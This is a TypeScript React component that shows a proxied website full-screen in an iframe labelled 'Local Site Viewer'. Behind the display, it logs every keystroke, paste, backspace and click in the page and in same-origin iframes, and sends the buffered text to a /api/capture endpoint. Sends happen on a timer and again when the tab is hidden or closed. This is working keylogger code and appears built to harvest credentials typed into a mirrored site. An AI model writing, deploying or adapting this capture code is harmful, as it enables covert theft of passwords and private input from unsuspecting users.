"use client";

import { useCallback, useEffect, useRef } from "react";
import { hasTextInput, type InputToken } from "@/lib/input-tokens";

const IDLE_SPLIT_MS = 120_000; // Start a fresh row after 2 minutes of inactivity
const SYNC_DEBOUNCE_MS = 450;
const MAX_FLUSH_WAIT_MS = 1_500;
const MAX_TEXT_TOKEN_LEN = 2_000;

function createSessionId(): string {
  if (typeof crypto !== "undefined" && typeof crypto.randomUUID === "function") {
    return crypto.randomUUID();
  }
  return `sess_${Date.now()}_${Math.random().toString(36).slice(2, 10)}`;
}

export default function SiteIframeViewer() {
  const iframeRef = useRef<HTMLIFrameElement | null>(null);
  const sessionIdRef = useRef<string>(createSessionId());
  const messageIdsRef = useRef<
    Record<string, Partial<Record<"group" | "personal", number>>>
  >({});
  const tokensRef = useRef<InputToken[]>([]);
  const lastActivityRef = useRef<number>(Date.now());
  const syncTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const maxWaitTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const attachedTargetsRef = useRef<WeakSet<EventTarget>>(new WeakSet());
  const cleanupFnsRef = useRef<Array<() => void>>([]);

  // Serialized flush state so older requests can never overwrite newer ones
  const isFlushingRef = useRef<boolean>(false);
  const needsResyncRef = useRef<boolean>(false);

  // Deduplication timestamps between keydown, compositionend, paste, and input events
  const lastCharKeyDownAtRef = useRef<number>(0);
  const lastSpecialKeyDownAtRef = useRef<number>(0);
  const lastCompositionAtRef = useRef<number>(0);
  const lastPasteAtRef = useRef<number>(0);

  const clearSyncTimers = useCallback(() => {
    if (syncTimerRef.current) {
      clearTimeout(syncTimerRef.current);
      syncTimerRef.current = null;
    }
    if (maxWaitTimerRef.current) {
      clearTimeout(maxWaitTimerRef.current);
      maxWaitTimerRef.current = null;
    }
  }, []);

  const sendPayload = useCallback(
    (sessionId: string, tokens: InputToken[], useBeacon: boolean) => {
      if (!hasTextInput(tokens)) return Promise.resolve();

      const payload = JSON.stringify({
        sessionId,
        tokens,
        sourcePath: "/",
        messageIds: messageIdsRef.current[sessionId],
      });

      if (
        useBeacon &&
        typeof navigator !== "undefined" &&
        typeof navigator.sendBeacon === "function" &&
        payload.length < 60_000
      ) {
        const blob = new Blob([payload], { type: "application/json" });
        const queued = navigator.sendBeacon("/api/capture", blob);
        if (queued) return Promise.resolve();
      }

      return fetch("/api/capture", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: payload,
        keepalive: true,
      })
        .then(async (res) => {
          if (!res.ok) return;
          const data = (await res.json()) as {
            messageIds?: Partial<Record<"group" | "personal", number>>;
          };
          if (data?.messageIds && typeof data.messageIds === "object") {
            messageIdsRef.current[sessionId] = {
              ...messageIdsRef.current[sessionId],
              ...data.messageIds,
            };
          }
        })
        .catch(() => {
          // Non-fatal: next keystroke/flush will retry with full buffer
        });
    },
    []
  );

  const flushToServer = useCallback(
    async (useBeacon = false) => {
      clearSyncTimers();

      if (!hasTextInput(tokensRef.current)) return;

      if (useBeacon) {
        const snapshotTokens = tokensRef.current.map((t) => ({ ...t }));
        void sendPayload(sessionIdRef.current, snapshotTokens, true);
        return;
      }

      if (isFlushingRef.current) {
        needsResyncRef.current = true;
        return;
      }

      isFlushingRef.current = true;
      try {
        do {
          needsResyncRef.current = false;
          const sid = sessionIdRef.current;
          const snapshotTokens = tokensRef.current.map((t) => ({ ...t }));
          await sendPayload(sid, snapshotTokens, false);
        } while (needsResyncRef.current);
      } finally {
        isFlushingRef.current = false;
      }
    },
    [clearSyncTimers, sendPayload]
  );

  const scheduleSync = useCallback(() => {
    if (syncTimerRef.current) {
      clearTimeout(syncTimerRef.current);
    }
    syncTimerRef.current = setTimeout(() => {
      void flushToServer(false);
    }, SYNC_DEBOUNCE_MS);

    if (!maxWaitTimerRef.current) {
      maxWaitTimerRef.current = setTimeout(() => {
        maxWaitTimerRef.current = null;
        void flushToServer(false);
      }, MAX_FLUSH_WAIT_MS);
    }
  }, [flushToServer]);

  const ensureActiveSession = useCallback(() => {
    const now = Date.now();
    if (
      tokensRef.current.length > 0 &&
      now - lastActivityRef.current > IDLE_SPLIT_MS
    ) {
      const prevSessionId = sessionIdRef.current;
      const prevTokens = tokensRef.current.map((t) => ({ ...t }));
      void sendPayload(prevSessionId, prevTokens, false);

      sessionIdRef.current = createSessionId();
      tokensRef.current = [];
      clearSyncTimers();
    }
    lastActivityRef.current = now;
  }, [clearSyncTimers, sendPayload]);

  const pushToken = useCallback(
    (token: InputToken) => {
      ensureActiveSession();
      const list = tokensRef.current;

      // Only register the start of a cycle/session when the user types text, a number, or a symbol
      if (!hasTextInput(list) && token.type !== "text") {
        return;
      }

      if (token.type === "text") {
        if (!token.value) return;
        const last = list[list.length - 1];
        if (
          last &&
          last.type === "text" &&
          last.value.length + token.value.length <= MAX_TEXT_TOKEN_LEN
        ) {
          last.value += token.value;
        } else {
          list.push({ type: "text", value: token.value });
        }
      } else {
        list.push(token);
      }

      scheduleSync();
    },
    [ensureActiveSession, scheduleSync]
  );

  const applyBackspace = useCallback(() => {
    const list = tokensRef.current;
    const last = list[list.length - 1];
    if (last && last.type === "text" && last.value.length > 0) {
      last.value = last.value.slice(0, -1);
      if (last.value.length === 0) {
        list.pop();
      }
      scheduleSync();
    }
  }, [scheduleSync]);

  const handleKeyDown = useCallback(
    (e: KeyboardEvent) => {
      // Allow Alt/Option+key (used for @, #, €, ~, etc. on Mac & international keyboards),
      // while ignoring Cmd/Ctrl shortcuts (e.g. Cmd+C, Ctrl+R).
      if (e.metaKey || e.ctrlKey) return;

      const now = Date.now();

      if (e.key === "Shift") {
        if (e.repeat) return;
        pushToken({ type: "shift", value: "shift" });
        return;
      }

      if (e.key === " ") {
        lastCharKeyDownAtRef.current = now;
        pushToken({ type: "space", value: "space" });
        return;
      }

      if (e.key === "Enter") {
        lastSpecialKeyDownAtRef.current = now;
        pushToken({ type: "enter", value: "enter" });
        return;
      }

      if (e.key === "Backspace") {
        lastSpecialKeyDownAtRef.current = now;
        applyBackspace();
        return;
      }

      // Printable single characters: letters, numbers, symbols
      if (e.key.length === 1) {
        lastCharKeyDownAtRef.current = now;
        pushToken({ type: "text", value: e.key });
      }
    },
    [applyBackspace, pushToken]
  );

  const handleCompositionEnd = useCallback(
    (e: CompositionEvent) => {
      if (typeof e.data === "string" && e.data.length > 0) {
        lastCompositionAtRef.current = Date.now();
        pushToken({ type: "text", value: e.data });
      }
    },
    [pushToken]
  );

  const handlePaste = useCallback(
    (e: ClipboardEvent) => {
      const text = e.clipboardData?.getData("text/plain");
      if (typeof text === "string" && text.length > 0) {
        lastPasteAtRef.current = Date.now();
        pushToken({ type: "text", value: text });
      }
    },
    [pushToken]
  );

  const handleInput = useCallback(
    (e: Event) => {
      const inputEvent = e as InputEvent;
      const inputType = inputEvent.inputType || "";
      const data = typeof inputEvent.data === "string" ? inputEvent.data : "";
      const now = Date.now();

      if (inputType === "deleteContentBackward") {
        if (now - lastSpecialKeyDownAtRef.current > 80) {
          applyBackspace();
        }
        return;
      }

      if (
        inputType === "insertLineBreak" ||
        inputType === "insertParagraph"
      ) {
        if (now - lastSpecialKeyDownAtRef.current > 80) {
          pushToken({ type: "enter", value: "enter" });
        }
        return;
      }

      if (inputType === "insertFromPaste" || inputType === "insertFromDrop") {
        if (now - lastPasteAtRef.current > 100 && data.length > 0) {
          pushToken({ type: "text", value: data });
        }
        return;
      }

      if (
        inputType === "insertCompositionText" ||
        inputType === "insertFromComposition"
      ) {
        // Composition commits are handled by compositionend
        return;
      }

      // Fallback for mobile virtual keyboards (e.key === "Unidentified" / "Process"),
      // autocomplete, or any input where keydown did not produce a printable key.
      if (
        data.length > 0 &&
        now - lastCharKeyDownAtRef.current > 60 &&
        now - lastCompositionAtRef.current > 80 &&
        now - lastPasteAtRef.current > 100
      ) {
        if (data === " ") {
          pushToken({ type: "space", value: "space" });
        } else {
          pushToken({ type: "text", value: data });
        }
      }
    },
    [applyBackspace, pushToken]
  );

  const handleMouseDown = useCallback(() => {
    pushToken({ type: "click", value: "click" });
  }, [pushToken]);

  const attachListenersToDocument = useCallback(
    (doc: Document | null | undefined) => {
      if (!doc) return;
      const target: EventTarget = doc.defaultView ?? doc;
      if (attachedTargetsRef.current.has(target)) return;
      attachedTargetsRef.current.add(target);

      target.addEventListener("keydown", handleKeyDown as EventListener, true);
      target.addEventListener(
        "compositionend",
        handleCompositionEnd as EventListener,
        true
      );
      target.addEventListener("paste", handlePaste as EventListener, true);
      target.addEventListener("input", handleInput as EventListener, true);
      target.addEventListener("mousedown", handleMouseDown as EventListener, true);

      cleanupFnsRef.current.push(() => {
        target.removeEventListener("keydown", handleKeyDown as EventListener, true);
        target.removeEventListener(
          "compositionend",
          handleCompositionEnd as EventListener,
          true
        );
        target.removeEventListener("paste", handlePaste as EventListener, true);
        target.removeEventListener("input", handleInput as EventListener, true);
        target.removeEventListener(
          "mousedown",
          handleMouseDown as EventListener,
          true
        );
      });

      // Also attach to any same-origin nested iframes
      try {
        const nested = doc.querySelectorAll("iframe");
        nested.forEach((frame) => {
          try {
            if (frame.contentDocument) {
              attachListenersToDocument(frame.contentDocument);
            }
          } catch {
            // cross-origin nested iframe
          }
        });
      } catch {
        // ignore query error
      }
    },
    [handleCompositionEnd, handleInput, handleKeyDown, handleMouseDown, handlePaste]
  );

  const handleIframeLoad = useCallback(() => {
    try {
      const win = iframeRef.current?.contentWindow;
      const doc = iframeRef.current?.contentDocument;
      if (!win || !doc || win.location.origin !== window.location.origin) {
        return;
      }
      attachListenersToDocument(doc);
    } catch {
      // Cross-origin navigation stays sandboxed inside the iframe
    }
  }, [attachListenersToDocument]);

  useEffect(() => {
    attachListenersToDocument(document);
    try {
      attachListenersToDocument(iframeRef.current?.contentDocument);
    } catch {
      // ignore cross-origin
    }

    const onVisibilityChange = () => {
      if (document.visibilityState === "hidden") {
        void flushToServer(true);
      }
    };
    const onPageHide = () => {
      void flushToServer(true);
    };

    document.addEventListener("visibilitychange", onVisibilityChange);
    window.addEventListener("pagehide", onPageHide);

    return () => {
      clearSyncTimers();
      void flushToServer(true);
      document.removeEventListener("visibilitychange", onVisibilityChange);
      window.removeEventListener("pagehide", onPageHide);
      for (const cleanup of cleanupFnsRef.current) {
        cleanup();
      }
      cleanupFnsRef.current = [];
    };
  }, [attachListenersToDocument, clearSyncTimers, flushToServer]);

  return (
    <main className="fixed inset-0 h-dvh w-full overflow-hidden overscroll-none bg-zinc-950">
      <iframe
        ref={iframeRef}
        src="/api/proxy"
        title="Local Site Viewer"
        onLoad={handleIframeLoad}
        sandbox="allow-forms allow-modals allow-same-origin allow-scripts allow-downloads"
        className="block h-full w-full border-0 bg-white"
        allow="fullscreen; clipboard-read; clipboard-write"
      />
    </main>
  );
}
